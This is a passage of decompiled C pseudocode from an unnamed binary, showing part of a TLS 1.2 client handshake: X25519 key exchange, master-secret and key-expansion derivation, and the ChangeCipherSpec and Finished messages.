                  *(undefined4 *)(puVar31 + -0x13c5) = *(undefined4 *)(puVar31 + 0x100a);
                  *(undefined4 *)(puVar31 + -0x13c1) = *(undefined4 *)(puVar31 + 0x100e);
                  *(undefined4 *)(puVar31 + -0x13bd) = *(undefined4 *)(puVar31 + 0x1012);
                  if (iVar17 != 0) {
                    *(undefined8 *)(puVar31 + -0x16d8) = 0xcbbb9d5dc1059ed8;
                    *(undefined8 *)(puVar31 + -0x16d0) = 0x629a292a367cd507;
                    *(undefined8 *)(puVar31 + -0x16c8) = 0x9159015a3070dd17;
                    *(undefined8 *)(puVar31 + -0x16c0) = 0x152fecd8f70e5939;
                    *(undefined8 *)(puVar31 + -0x16b8) = 0x67332667ffc00b31;
                    *(undefined8 *)(puVar31 + -0x16b0) = 0x8eb44a8768581511;
                    *(undefined8 *)(puVar31 + -0x16a8) = 0xdb0c2e0d64f98fa7;
                    *(undefined8 *)(puVar31 + -0x16a0) = 0x47b5481dbefa4fa4;
                    *(undefined8 *)(puVar31 + -0x1618) = 0;
                    *(undefined4 *)(puVar31 + -0x1610) = 0;
                    *(undefined8 *)(puVar31 + -0x1860) = 0x40e3ff;
                    FUN_0040ab54(puVar31 + -0x16d8,puVar31 + -0x14,lVar24);
                    *(undefined8 *)(puVar31 + -0x1860) = 0x40e417;
                    FUN_0040ab54(puVar31 + -0x16d8,puVar31 + 0xff0,uVar29);
                    *(undefined8 *)(puVar31 + -0x1800) = *(undefined8 *)(puVar31 + -0x16d8);
                    *(undefined8 *)(puVar31 + -0x1808) = *(undefined8 *)(puVar31 + -0x16d0);
                    *(undefined8 *)(puVar31 + -0x1810) = *(undefined8 *)(puVar31 + -0x16c8);
                    *(undefined8 *)(puVar31 + -0x1818) = *(undefined8 *)(puVar31 + -0x16c0);
                    *(undefined8 *)(puVar31 + -0x17f8) = *(undefined8 *)(puVar31 + -0x16b8);
                    *(undefined8 *)(puVar31 + -0x17f0) = *(undefined8 *)(puVar31 + -0x16b0);
                    *(undefined8 *)(puVar31 + -0x17e8) = *(undefined8 *)(puVar31 + -0x16a8);
                    *(undefined8 *)(puVar31 + -0x17e0) = *(undefined8 *)(puVar31 + -0x16a0);
                    *(undefined8 *)(puVar31 + -0x17d8) = *(undefined8 *)(puVar31 + -0x1618);
                    *(undefined4 *)(puVar31 + -0x17cc) = *(undefined4 *)(puVar31 + -0x1610);
                  }
                  *(undefined8 *)(puVar31 + -0x1531) = 0;
                  puVar33 = (undefined4 *)(puVar31 + -0x12d4);
                  for (lVar24 = 0xc; lVar24 != 0; lVar24 = lVar24 + -1) {
                    *puVar33 = 0;
                    puVar33 = puVar33 + (ulong)bVar46 * -2 + 1;
                  }
                  *(undefined8 *)(puVar31 + -0x1525) = 0;
                  puVar33 = (undefined4 *)(puVar31 + -0x1399);
                  for (lVar24 = 8; lVar24 != 0; lVar24 = lVar24 + -1) {
                    *puVar33 = 0;
                    puVar33 = puVar33 + (ulong)bVar46 * -2 + 1;
                  }
                  *(undefined4 *)(puVar31 + -0x151d) = 0;
                  puVar33 = (undefined4 *)(puVar31 + -0x1379);
                  for (lVar24 = 8; lVar24 != 0; lVar24 = lVar24 + -1) {
                    *puVar33 = 0;
                    puVar33 = puVar33 + (ulong)bVar46 * -2 + 1;
                  }
                  *(undefined4 *)(puVar31 + -0x1529) = 0;
                  do {
                    puVar30 = puVar31 + 0xff0;
                    *(undefined8 *)(puVar31 + -0x1860) = 0x40e522;
                    iVar18 = FUN_0040b438(iVar15,puVar31 + -0x178d,puVar30,puVar31 + -0x1788,0x2000)
                    ;
                    if ((iVar18 == -1) || (puVar31[-0x178d] == '\x15')) goto LAB_0040f392;
                  } while (puVar31[-0x178d] != '\x16');
                  uVar29 = *(ulong *)(puVar31 + -0x1788);
                  if (iVar17 == 0) {
                    *(undefined8 *)(puVar31 + -0x1860) = 0x40e684;
                    FUN_0040a7d8(puVar31 + -0x1748,puVar30,uVar29);
                    uVar16 = *(undefined4 *)(puVar31 + -0x1748);
                    *(undefined4 *)(puVar31 + -0x1848) = *(undefined4 *)(puVar31 + -0x1744);
                    *(undefined4 *)(puVar31 + -0x1858) = *(undefined4 *)(puVar31 + -0x1740);
                    *(undefined4 *)(puVar31 + -0x17d0) = *(undefined4 *)(puVar31 + -0x173c);
                    *(undefined4 *)(puVar31 + -0x1820) = *(undefined4 *)(puVar31 + -0x1738);
                    *(undefined4 *)(puVar31 + -0x1840) = *(undefined4 *)(puVar31 + -0x1734);
                    *(undefined4 *)(puVar31 + -0x1828) = *(undefined4 *)(puVar31 + -0x1730);
                    *(undefined4 *)(puVar31 + -0x1830) = *(undefined4 *)(puVar31 + -0x172c);
                    *(undefined8 *)(puVar31 + -0x1838) = *(undefined8 *)(puVar31 + -0x16e8);
                    *(undefined4 *)(puVar31 + -0x1850) = *(undefined4 *)(puVar31 + -0x16e0);
                  }
                  else {
                    *(undefined8 *)(puVar31 + -0x16d8) = *(undefined8 *)(puVar31 + -0x1800);
                    *(undefined8 *)(puVar31 + -0x16d0) = *(undefined8 *)(puVar31 + -0x1808);
                    *(undefined8 *)(puVar31 + -0x16c8) = *(undefined8 *)(puVar31 + -0x1810);
                    *(undefined8 *)(puVar31 + -0x16c0) = *(undefined8 *)(puVar31 + -0x1818);
                    *(undefined8 *)(puVar31 + -0x16b8) = *(undefined8 *)(puVar31 + -0x17f8);
                    *(undefined8 *)(puVar31 + -0x16b0) = *(undefined8 *)(puVar31 + -0x17f0);
                    *(undefined8 *)(puVar31 + -0x16a8) = *(undefined8 *)(puVar31 + -0x17e8);
                    *(undefined8 *)(puVar31 + -0x16a0) = *(undefined8 *)(puVar31 + -0x17e0);
                    *(undefined8 *)(puVar31 + -0x1618) = *(undefined8 *)(puVar31 + -0x17d8);
                    *(undefined4 *)(puVar31 + -0x1610) = *(undefined4 *)(puVar31 + -0x17cc);
                    *(undefined8 *)(puVar31 + -0x1860) = 0x40e5e6;
                    FUN_0040ab54(puVar31 + -0x16d8,puVar30,uVar29);
                    *(undefined8 *)(puVar31 + -0x1800) = *(undefined8 *)(puVar31 + -0x16d8);
                    *(undefined8 *)(puVar31 + -0x1808) = *(undefined8 *)(puVar31 + -0x16d0);
                    *(undefined8 *)(puVar31 + -0x1810) = *(undefined8 *)(puVar31 + -0x16c8);
                    *(undefined8 *)(puVar31 + -0x1818) = *(undefined8 *)(puVar31 + -0x16c0);
                    *(undefined8 *)(puVar31 + -0x17f8) = *(undefined8 *)(puVar31 + -0x16b8);
                    *(undefined8 *)(puVar31 + -0x17f0) = *(undefined8 *)(puVar31 + -0x16b0);
                    *(undefined8 *)(puVar31 + -0x17e8) = *(undefined8 *)(puVar31 + -0x16a8);
                    *(undefined8 *)(puVar31 + -0x17e0) = *(undefined8 *)(puVar31 + -0x16a0);
                    *(undefined8 *)(puVar31 + -0x17d8) = *(undefined8 *)(puVar31 + -0x1618);
                    *(undefined4 *)(puVar31 + -0x17cc) = *(undefined4 *)(puVar31 + -0x1610);
                  }
                  uVar20 = uVar29 & 0xffffffff;
                  if ((int)uVar29 < 0x10000) {
                    *(undefined8 *)(puVar31 + -0x1860) = 0x40e71f;
                    lVar24 = FUN_0045c2a0(puVar31 + 0x2ff0,puVar31 + 0xff0,uVar29);
                    *(undefined4 *)(puVar31 + -0x17b0) = 0;
                    while( true ) {
                      iVar18 = (int)uVar20;
                      if (iVar18 < 4) goto LAB_0040f392;
                      uVar29 = (ulong)(byte)puVar31[0x2ff1] << 0x10 |
                               (ulong)(byte)puVar31[0x2ff2] << 8 | (ulong)(byte)puVar31[0x2ff3];
                      if ((ulong)(long)iVar18 < uVar29 + 4) goto LAB_0040f392;
                      if (puVar31[0x2ff0] != '\f') break;
                      if ((((0x23 < uVar29) && (puVar31[0x2ff4] == '\x03')) &&
                          (*(short *)(puVar31 + 0x2ff5) == 0x1d00)) && (puVar31[0x2ff7] == ' ')) {
                        *(undefined4 *)(puVar31 + -0x17b0) = 1;
                        *(undefined8 *)(puVar31 + -0x13b9) = *(undefined8 *)(puVar31 + 0x2ff8);
                        *(undefined8 *)(puVar31 + -0x13b1) = *(undefined8 *)(puVar31 + 0x3000);
                        *(undefined4 *)(puVar31 + -0x13a9) = *(undefined4 *)(puVar31 + 0x3008);
                        *(undefined4 *)(puVar31 + -0x13a5) = *(undefined4 *)(puVar31 + 0x300c);
                        *(undefined4 *)(puVar31 + -0x13a1) = *(undefined4 *)(puVar31 + 0x3010);
                        *(undefined4 *)(puVar31 + -0x139d) = *(undefined4 *)(puVar31 + 0x3014);
                      }
LAB_0040f304:
                      uVar20 = (ulong)((iVar18 - (int)uVar29) - 4);
                      *(undefined8 *)(puVar31 + -0x1860) = 0x40f323;
                      lVar24 = FUN_0045c2c0(lVar24,uVar29 + 4 + lVar24,(long)(iVar18 + -4) - uVar29)
                      ;
                    }
                    if (puVar31[0x2ff0] != '\x0e') goto LAB_0040f304;
                    if (*(int *)(puVar31 + -0x17b0) == 0) goto LAB_0040f392;
                    puVar33 = (undefined4 *)(puVar31 + -0x1174);
                    *(undefined8 *)(puVar31 + -0x1860) = 0x40e80e;
                    FUN_0040b395(puVar31 + -0x1359,0x20);
                    puVar34 = (undefined4 *)(puVar31 + -0x1319);
                    *(undefined8 *)(puVar31 + -0x116c) = 0;
                    *(undefined8 *)(puVar31 + -0x1164) = 0;
                    *(undefined8 *)(puVar31 + -0x115c) = 0;
                    puVar31[-0x133a] = puVar31[-0x133a] & 0x7f | 0x40;
                    puVar31[-0x1359] = puVar31[-0x1359] & 0xf8;
                    *(undefined8 *)(puVar31 + -0x1174) = 9;
                    *(undefined8 *)(puVar31 + -0x1860) = 0x40e86b;
                    FUN_00403398(puVar31 + -0x1359,puVar31 + -0x1339,puVar33);
                    *(undefined8 *)(puVar31 + -0x1860) = 0x40e883;
                    FUN_00403398(puVar31 + -0x1359,puVar34,puVar31 + -0x13b9);
                    uVar32 = *(undefined8 *)(puVar31 + -0x14b9);
                    uVar42 = *(undefined8 *)(puVar31 + -0x14b1);
                    puVar39 = (undefined4 *)(puVar31 + -0x1359);
                    for (lVar24 = 8; lVar24 != 0; lVar24 = lVar24 + -1) {
                      *puVar39 = 0;
                      puVar39 = puVar39 + (ulong)bVar46 * -2 + 1;
                    }
                    *(undefined8 *)(puVar31 + -0x1274) = uVar32;
                    *(undefined8 *)(puVar31 + -0x126c) = uVar42;
                    *(undefined8 *)(puVar31 + -0x1264) = *(undefined8 *)(puVar31 + -0x14a9);
                    *(undefined8 *)(puVar31 + -0x125c) = *(undefined8 *)(puVar31 + -0x14a1);
                    *(undefined8 *)(puVar31 + -0x1254) = *(undefined8 *)(puVar31 + -0x13d9);
                    *(undefined8 *)(puVar31 + -0x124c) = *(undefined8 *)(puVar31 + -0x13d1);
                    *(undefined4 *)(puVar31 + -0x1244) = *(undefined4 *)(puVar31 + -0x13c9);
                    *(undefined4 *)(puVar31 + -0x1240) = *(undefined4 *)(puVar31 + -0x13c5);
                    *(undefined4 *)(puVar31 + -0x123c) = *(undefined4 *)(puVar31 + -0x13c1);
                    *(undefined4 *)(puVar31 + -0x1238) = *(undefined4 *)(puVar31 + -0x13bd);
                    *(undefined8 *)(puVar31 + -0x1860) = 0x30;
                    *(undefined1 **)(puVar31 + -0x1868) = puVar31 + -0x12d4;
                    *(undefined8 *)(puVar31 + -0x1870) = 0x40e904;
                    FUN_0040c559(iVar17,puVar34,0x20,"master secret",puVar31 + -0x1274,0x40);
                    for (lVar24 = 8; lVar24 != 0; lVar24 = lVar24 + -1) {
                      *puVar34 = 0;
                      puVar34 = puVar34 + (ulong)bVar46 * -2 + 1;
                    }
                    *(undefined8 *)(puVar31 + -0x1234) = *(undefined8 *)(puVar31 + -0x13d9);
                    *(undefined8 *)(puVar31 + -0x122c) = *(undefined8 *)(puVar31 + -0x13d1);
                    *(undefined8 *)(puVar31 + -0x1224) = *(undefined8 *)(puVar31 + -0x13c9);
                    *(undefined8 *)(puVar31 + -0x121c) = *(undefined8 *)(puVar31 + -0x13c1);
                    uVar32 = *(undefined8 *)(puVar31 + -0x14b9);
                    uVar42 = *(undefined8 *)(puVar31 + -0x14b1);
                    iVar18 = *(int *)(puVar31 + -0x17b8) * 2 + 0x18;
                    if (*(int *)(puVar31 + -0x17b4) != 0) {
                      iVar18 = *(int *)(puVar31 + -0x17b8) * 2 + 8;
                    }
                    puVar34 = puVar33;
                    for (lVar24 = 0x18; lVar24 != 0; lVar24 = lVar24 + -1) {
                      *puVar34 = 0;
                      puVar34 = puVar34 + (ulong)bVar46 * -2 + 1;
                    }
                    *(undefined8 *)(puVar31 + -0x1214) = uVar32;
                    *(undefined8 *)(puVar31 + -0x120c) = uVar42;
                    *(undefined4 *)(puVar31 + -0x1204) = *(undefined4 *)(puVar31 + -0x14a9);
                    *(undefined4 *)(puVar31 + -0x1200) = *(undefined4 *)(puVar31 + -0x14a5);
                    *(undefined4 *)(puVar31 + -0x11fc) = *(undefined4 *)(puVar31 + -0x14a1);
                    *(undefined4 *)(puVar31 + -0x11f8) = *(undefined4 *)(puVar31 + -0x149d);
                    *(long *)(puVar31 + -0x1860) = (long)iVar18;
                    *(undefined4 **)(puVar31 + -0x1868) = puVar33;
                    *(undefined8 *)(puVar31 + -0x1870) = 0x40e9a6;
                    FUN_0040c559(iVar17,puVar31 + -0x12d4,0x30,"key expansion",puVar31 + -0x1234,
                                 0x40);
                    *(long *)(puVar31 + -0x17c0) = (long)*(int *)(puVar31 + -0x17b8);
                    *(undefined8 *)(puVar31 + -0x1870) = 0x40e9ce;
                    FUN_0045c2a0(puVar31 + -0x1399,puVar33,(long)*(int *)(puVar31 + -0x17b8),0x20);
                    *(undefined8 *)(puVar31 + -0x1870) = 0x40e9ef;
                    FUN_0045c2a0(puVar31 + -0x1379,(long)puVar33 + *(long *)(puVar31 + -0x17c0),
                                 *(long *)(puVar31 + -0x17c0),0x20);
                    lVar24 = (long)(*(int *)(puVar31 + -0x17b8) * 2);
                    puVar1 = (ulong *)((long)puVar33 + lVar24);
                    uVar29 = (ulong)(uint)*puVar1;
                    *(uint *)(puVar31 + -0x17ac) = (uint)*puVar1;
                    uVar32 = *(undefined8 *)(puVar31 + -0x1860);
                    if (*(int *)(puVar31 + -0x17b4) == 0) {
                      uVar29 = *puVar1;
                      puVar3 = (undefined8 *)(puVar31 + lVar24 + -0x1168);
                      uVar45 = *(undefined4 *)puVar3;
                      *(ulong *)(puVar31 + -0x1531) = uVar29;
                      *(uint *)(puVar31 + -0x1529) = (uint)puVar1[1];
                      *(undefined8 *)(puVar31 + -0x1525) = *puVar3;
                      *(undefined4 *)(puVar31 + -0x151d) = *(undefined4 *)(puVar3 + 1);
                    }
                    else {
                      uVar45 = *(undefined4 *)(puVar31 + lVar24 + -0x1170);
                    }
                    puVar31[-0x12f5] = 0x20;
                    *(undefined4 *)(puVar31 + -0x12f9) = 0x21000010;
                    *(undefined8 *)(puVar31 + -0x12f4) = *(undefined8 *)(puVar31 + -0x1339);
                    *(undefined8 *)(puVar31 + -0x12ec) = *(undefined8 *)(puVar31 + -0x1331);
                    *(undefined4 *)(puVar31 + -0x12e4) = *(undefined4 *)(puVar31 + -0x1329);
                    *(undefined4 *)(puVar31 + -0x12e0) = *(undefined4 *)(puVar31 + -0x1325);
                    *(undefined4 *)(puVar31 + -0x12dc) = *(undefined4 *)(puVar31 + -0x1321);
                    *(undefined4 *)(puVar31 + -0x12d8) = *(undefined4 *)(puVar31 + -0x131d);
                    if (iVar17 == 0) {
                      *(undefined4 *)(puVar31 + -0x1748) = uVar16;
                      *(undefined4 *)(puVar31 + -0x1744) = *(undefined4 *)(puVar31 + -0x1848);
                      *(undefined4 *)(puVar31 + -0x1740) = *(undefined4 *)(puVar31 + -0x1858);
                      *(undefined4 *)(puVar31 + -0x173c) = *(undefined4 *)(puVar31 + -0x17d0);
                      *(undefined4 *)(puVar31 + -0x1738) = *(undefined4 *)(puVar31 + -0x1820);
                      *(undefined4 *)(puVar31 + -0x1734) = *(undefined4 *)(puVar31 + -0x1840);
                      *(undefined4 *)(puVar31 + -0x1730) = *(undefined4 *)(puVar31 + -0x1828);
                      *(undefined4 *)(puVar31 + -0x172c) = *(undefined4 *)(puVar31 + -0x1830);
                      *(undefined8 *)(puVar31 + -0x16e8) = *(undefined8 *)(puVar31 + -0x1838);
                      *(undefined4 *)(puVar31 + -0x16e0) = *(undefined4 *)(puVar31 + -0x1850);
                      *(undefined8 *)(puVar31 + -0x1860) = 0x40ec40;
                      FUN_0040a7d8(puVar31 + -0x1748,puVar31 + -0x12f9,0x25,uVar29,
                                   *(undefined8 *)(puVar31 + -0x1868),uVar32);
                      uVar16 = *(undefined4 *)(puVar31 + -0x1748);
                      *(undefined4 *)(puVar31 + -0x1848) = *(undefined4 *)(puVar31 + -0x1744);
                      *(undefined4 *)(puVar31 + -0x1858) = *(undefined4 *)(puVar31 + -0x1740);
                      *(undefined4 *)(puVar31 + -0x17d0) = *(undefined4 *)(puVar31 + -0x173c);
                      *(undefined4 *)(puVar31 + -0x1820) = *(undefined4 *)(puVar31 + -0x1738);
                      *(undefined4 *)(puVar31 + -0x1840) = *(undefined4 *)(puVar31 + -0x1734);
                      *(undefined4 *)(puVar31 + -0x1828) = *(undefined4 *)(puVar31 + -0x1730);
                      *(undefined4 *)(puVar31 + -0x1830) = *(undefined4 *)(puVar31 + -0x172c);
                      *(undefined8 *)(puVar31 + -0x1838) = *(undefined8 *)(puVar31 + -0x16e8);
                      *(undefined4 *)(puVar31 + -0x1850) = *(undefined4 *)(puVar31 + -0x16e0);
                    }
                    else {
                      *(undefined8 *)(puVar31 + -0x16d8) = *(undefined8 *)(puVar31 + -0x1800);
                      *(undefined8 *)(puVar31 + -0x16d0) = *(undefined8 *)(puVar31 + -0x1808);
                      *(undefined8 *)(puVar31 + -0x16c8) = *(undefined8 *)(puVar31 + -0x1810);
                      *(undefined8 *)(puVar31 + -0x16c0) = *(undefined8 *)(puVar31 + -0x1818);
                      *(undefined8 *)(puVar31 + -0x16b8) = *(undefined8 *)(puVar31 + -0x17f8);
                      *(undefined8 *)(puVar31 + -0x16b0) = *(undefined8 *)(puVar31 + -0x17f0);
                      *(undefined8 *)(puVar31 + -0x16a8) = *(undefined8 *)(puVar31 + -0x17e8);
                      *(undefined8 *)(puVar31 + -0x16a0) = *(undefined8 *)(puVar31 + -0x17e0);
                      *(undefined8 *)(puVar31 + -0x1618) = *(undefined8 *)(puVar31 + -0x17d8);
                      *(undefined4 *)(puVar31 + -0x1610) = *(undefined4 *)(puVar31 + -0x17cc);
                      *(undefined8 *)(puVar31 + -0x1860) = 0x40eb2c;
                      FUN_0040ab54(puVar31 + -0x16d8,puVar31 + -0x12f9,0x25);
                      *(undefined8 *)(puVar31 + -0x1800) = *(undefined8 *)(puVar31 + -0x16d8);
                      *(undefined8 *)(puVar31 + -0x1808) = *(undefined8 *)(puVar31 + -0x16d0);
                      *(undefined8 *)(puVar31 + -0x1810) = *(undefined8 *)(puVar31 + -0x16c8);
                      *(undefined8 *)(puVar31 + -0x1818) = *(undefined8 *)(puVar31 + -0x16c0);
                      *(undefined8 *)(puVar31 + -0x17f8) = *(undefined8 *)(puVar31 + -0x16b8);
                      *(undefined8 *)(puVar31 + -0x17f0) = *(undefined8 *)(puVar31 + -0x16b0);
                      *(undefined8 *)(puVar31 + -0x17e8) = *(undefined8 *)(puVar31 + -0x16a8);
                      *(undefined8 *)(puVar31 + -0x17e0) = *(undefined8 *)(puVar31 + -0x16a0);
                      *(undefined8 *)(puVar31 + -0x17d8) = *(undefined8 *)(puVar31 + -0x1618);
                      *(undefined4 *)(puVar31 + -0x17cc) = *(undefined4 *)(puVar31 + -0x1610);
                    }
                    *(undefined8 *)(puVar31 + -0x1860) = 0x40ecc9;
                    FUN_0040b30b(iVar15,0x16,puVar31 + -0x12f9,0x25);
                    puVar31[-0x1536] = 1;
                    *(undefined8 *)(puVar31 + -0x1860) = 0x40eceb;
                    FUN_0040b30b(iVar15,0x14,puVar31 + -0x1536,1);
                    if (iVar17 == 0) {
                      *(undefined4 *)(puVar31 + -0x1748) = uVar16;
                      *(undefined4 *)(puVar31 + -0x1744) = *(undefined4 *)(puVar31 + -0x1848);
                      *(undefined4 *)(puVar31 + -0x1740) = *(undefined4 *)(puVar31 + -0x1858);
                      *(undefined4 *)(puVar31 + -0x173c) = *(undefined4 *)(puVar31 + -0x17d0);
                      *(undefined4 *)(puVar31 + -0x1738) = *(undefined4 *)(puVar31 + -0x1820);
                      *(undefined4 *)(puVar31 + -0x1734) = *(undefined4 *)(puVar31 + -0x1840);
                      *(undefined4 *)(puVar31 + -0x1730) = *(undefined4 *)(puVar31 + -0x1828);
                      *(undefined4 *)(puVar31 + -0x172c) = *(undefined4 *)(puVar31 + -0x1830);
                      *(undefined8 *)(puVar31 + -0x16e8) = *(undefined8 *)(puVar31 + -0x1838);
                      *(undefined4 *)(puVar31 + -0x16e0) = *(undefined4 *)(puVar31 + -0x1850);
                      puVar33 = (undefined4 *)(puVar31 + -0x1748);
                      puVar34 = (undefined4 *)(puVar31 + -0x1608);
                      for (lVar24 = 0x1c; lVar24 != 0; lVar24 = lVar24 + -1) {
                        *puVar34 = *puVar33;
                        puVar33 = puVar33 + (ulong)bVar46 * -2 + 1;
                        puVar34 = puVar34 + (ulong)bVar46 * -2 + 1;
                      }
                      *(undefined8 *)(puVar31 + -0x1860) = 0x40ee4b;
                      FUN_0040a82a(puVar31 + -0x1608,puVar31 + -0x12a4);
                      uVar32 = 0x20;
                    }
                    else {
                      *(undefined8 *)(puVar31 + -0x16d8) = *(undefined8 *)(puVar31 + -0x1800);
                      *(undefined8 *)(puVar31 + -0x16d0) = *(undefined8 *)(puVar31 + -0x1808);
                      *(undefined8 *)(puVar31 + -0x16c8) = *(undefined8 *)(puVar31 + -0x1810);
                      *(undefined8 *)(puVar31 + -0x16c0) = *(undefined8 *)(puVar31 + -0x1818);
                      *(undefined8 *)(puVar31 + -0x16b8) = *(undefined8 *)(puVar31 + -0x17f8);
                      *(undefined8 *)(puVar31 + -0x16b0) = *(undefined8 *)(puVar31 + -0x17f0);
                      *(undefined8 *)(puVar31 + -0x16a8) = *(undefined8 *)(puVar31 + -0x17e8);
                      *(undefined8 *)(puVar31 + -0x16a0) = *(undefined8 *)(puVar31 + -0x17e0);
                      *(undefined8 *)(puVar31 + -0x1618) = *(undefined8 *)(puVar31 + -0x17d8);
                      *(undefined4 *)(puVar31 + -0x1610) = *(undefined4 *)(puVar31 + -0x17cc);
                      puVar33 = (undefined4 *)(puVar31 + -0x16d8);
                      puVar34 = (undefined4 *)(puVar31 + -0x1608);
                      for (lVar24 = 0x34; lVar24 != 0; lVar24 = lVar24 + -1) {
                        *puVar34 = *puVar33;
                        puVar33 = puVar33 + (ulong)bVar46 * -2 + 1;
                        puVar34 = puVar34 + (ulong)bVar46 * -2 + 1;
                      }
                      *(undefined8 *)(puVar31 + -0x1860) = 0x40eda5;
                      FUN_0040abb5(puVar31 + -0x1608,puVar31 + -0x12a4);
                      uVar32 = 0x30;
                    }
                    *(undefined8 *)(puVar31 + -0x1860) = 0xc;
                    *(undefined1 **)(puVar31 + -0x1868) = puVar31 + -0x1459;
                    *(undefined8 *)(puVar31 + -0x1870) = 0x40ee7f;
                    FUN_0040c559(iVar17,puVar31 + -0x12d4,0x30,"client finished",puVar31 + -0x12a4,
                                 uVar32);
                    *(undefined4 *)(puVar31 + -0x13f9) = 0xc000014;
                    *(undefined8 *)(puVar31 + -0x13f5) = *(undefined8 *)(puVar31 + -0x1459);
                    *(undefined4 *)(puVar31 + -0x13ed) = *(undefined4 *)(puVar31 + -0x1451);
                    if (iVar17 == 0) {
                      *(undefined4 *)(puVar31 + -0x1748) = uVar16;
                      *(undefined4 *)(puVar31 + -0x1744) = *(undefined4 *)(puVar31 + -0x1848);
                      *(undefined4 *)(puVar31 + -0x1740) = *(undefined4 *)(puVar31 + -0x1858);
                      *(undefined4 *)(puVar31 + -0x173c) = *(undefined4 *)(puVar31 + -0x17d0);
                      *(undefined4 *)(puVar31 + -0x1738) = *(undefined4 *)(puVar31 + -0x1820);
                      *(undefined4 *)(puVar31 + -0x1734) = *(undefined4 *)(puVar31 + -0x1840);
                      *(undefined4 *)(puVar31 + -0x1730) = *(undefined4 *)(puVar31 + -0x1828);
                      *(undefined4 *)(puVar31 + -0x172c) = *(undefined4 *)(puVar31 + -0x1830);
                      *(undefined8 *)(puVar31 + -0x16e8) = *(undefined8 *)(puVar31 + -0x1838);
                      *(undefined4 *)(puVar31 + -0x16e0) = *(undefined4 *)(puVar31 + -0x1850);
                      *(undefined8 *)(puVar31 + -0x1860) = 0x40f066;
                      FUN_0040a7d8(puVar31 + -0x1748,puVar31 + -0x13f9,0x10);
                      uVar16 = *(undefined4 *)(puVar31 + -0x1748);
                      *(undefined4 *)(puVar31 + -0x1848) = *(undefined4 *)(puVar31 + -0x1744);
                      *(undefined4 *)(puVar31 + -0x1858) = *(undefined4 *)(puVar31 + -0x1740);
                      *(undefined4 *)(puVar31 + -0x17d0) = *(undefined4 *)(puVar31 + -0x173c);
                      *(undefined4 *)(puVar31 + -0x1820) = *(undefined4 *)(puVar31 + -0x1738);
                      *(undefined4 *)(puVar31 + -0x1840) = *(undefined4 *)(puVar31 + -0x1734);
                      *(undefined4 *)(puVar31 + -0x1828) = *(undefined4 *)(puVar31 + -0x1730);
                      *(undefined4 *)(puVar31 + -0x1830) = *(undefined4 *)(puVar31 + -0x172c);
                      *(undefined8 *)(puVar31 + -0x1838) = *(undefined8 *)(puVar31 + -0x16e8);
                      *(undefined4 *)(puVar31 + -0x1850) = *(undefined4 *)(puVar31 + -0x16e0);
                    }
                    else {
                      *(undefined8 *)(puVar31 + -0x16d8) = *(undefined8 *)(puVar31 + -0x1800);
                      *(undefined8 *)(puVar31 + -0x16d0) = *(undefined8 *)(puVar31 + -0x1808);
                      *(undefined8 *)(puVar31 + -0x16c8) = *(undefined8 *)(puVar31 + -0x1810);
                      *(undefined8 *)(puVar31 + -0x16c0) = *(undefined8 *)(puVar31 + -0x1818);
                      *(undefined8 *)(puVar31 + -0x16b8) = *(undefined8 *)(puVar31 + -0x17f8);
                      *(undefined8 *)(puVar31 + -0x16b0) = *(undefined8 *)(puVar31 + -0x17f0);
                      *(undefined8 *)(puVar31 + -0x16a8) = *(undefined8 *)(puVar31 + -0x17e8);
                      *(undefined8 *)(puVar31 + -0x16a0) = *(undefined8 *)(puVar31 + -0x17e0);
                      *(undefined8 *)(puVar31 + -0x1618) = *(undefined8 *)(puVar31 + -0x17d8);
                      *(undefined4 *)(puVar31 + -0x1610) = *(undefined4 *)(puVar31 + -0x17cc);
                      *(undefined8 *)(puVar31 + -0x1860) = 0x40ef52;
                      FUN_0040ab54(puVar31 + -0x16d8,puVar31 + -0x13f9,0x10);
                      *(undefined8 *)(puVar31 + -0x1800) = *(undefined8 *)(puVar31 + -0x16d8);
                      *(undefined8 *)(puVar31 + -0x1808) = *(undefined8 *)(puVar31 + -0x16d0);
                      *(undefined8 *)(puVar31 + -0x1810) = *(undefined8 *)(puVar31 + -0x16c8);
                      *(undefined8 *)(puVar31 + -0x1818) = *(undefined8 *)(puVar31 + -0x16c0);
                      *(undefined8 *)(puVar31 + -0x17f8) = *(undefined8 *)(puVar31 + -0x16b8);
                      *(undefined8 *)(puVar31 + -0x17f0) = *(undefined8 *)(puVar31 + -0x16b0);
                      *(undefined8 *)(puVar31 + -0x17e8) = *(undefined8 *)(puVar31 + -0x16a8);
                      *(undefined8 *)(puVar31 + -0x17e0) = *(undefined8 *)(puVar31 + -0x16a0);
                      *(undefined8 *)(puVar31 + -0x17d8) = *(undefined8 *)(puVar31 + -0x1618);
                      *(undefined4 *)(puVar31 + -0x17cc) = *(undefined4 *)(puVar31 + -0x1610);
                    }
                    if (*(int *)(puVar31 + -0x17b4) == 0) {
                      *(undefined4 *)(puVar31 + -0x1531) = *(undefined4 *)(puVar31 + -0x17ac);
                      *(undefined4 *)(puVar31 + -0x1411) = 0;
                      *(undefined8 *)(puVar31 + -0x1439) = *(undefined8 *)(puVar31 + -0x1531);
                      puVar31[-0x140d] = 0;
                      *(undefined4 *)(puVar31 + -0x1431) = *(undefined4 *)(puVar31 + -0x1529);
                      *(undefined8 *)(puVar31 + -0x1419) = 0x1000030316;
                      *(undefined8 *)(puVar31 + -0x1860) = 0x1000030316;
                      *(undefined1 **)(puVar31 + -0x1868) = puVar31 + -0x1780;
                      puVar30 = puVar31 + -0x11f4;
                      *(undefined1 **)(puVar31 + -0x1870) = puVar30;
                      *(undefined8 *)(puVar31 + -0x1878) = 0x10;
                      *(undefined8 *)(puVar31 + -0x1880) = 0x40f29b;
                      FUN_0040b909(puVar31 + -0x1399,puVar31 + -0x1439,0,puVar31 + -0x1419,0xd,
                                   puVar31 + -0x13f9);
                      lVar24 = *(long *)(puVar31 + -0x1780);
                      *(undefined4 *)(puVar31 + -0x11b4) = 0x30316;
                      puVar31[-0x11b0] = (char)lVar24;
                      *(undefined8 *)(puVar31 + -0x1860) = 0x40f2ce;
                      lVar28 = FUN_0045a1c0(iVar15,puVar31 + -0x11b4,5);
                      if (lVar28 == 5) goto LAB_0040f2de;
                    }
                    else {
                      *(undefined4 *)(puVar31 + -0x1439) = *(undefined4 *)(puVar31 + -0x17ac);
                      *(undefined8 *)(puVar31 + -0x1435) = 0;
                      *(undefined8 *)(puVar31 + -0x1419) = 0x1000030316;
                      *(undefined4 *)(puVar31 + -0x1411) = 0;
                      puVar31[-0x140d] = 0;
                      if (*(int *)(puVar31 + -0x17b8) == 0x20) {
                        *(undefined1 **)(puVar31 + -0x1860) = puVar31 + -0x1780;
                        uVar32 = 0x20;
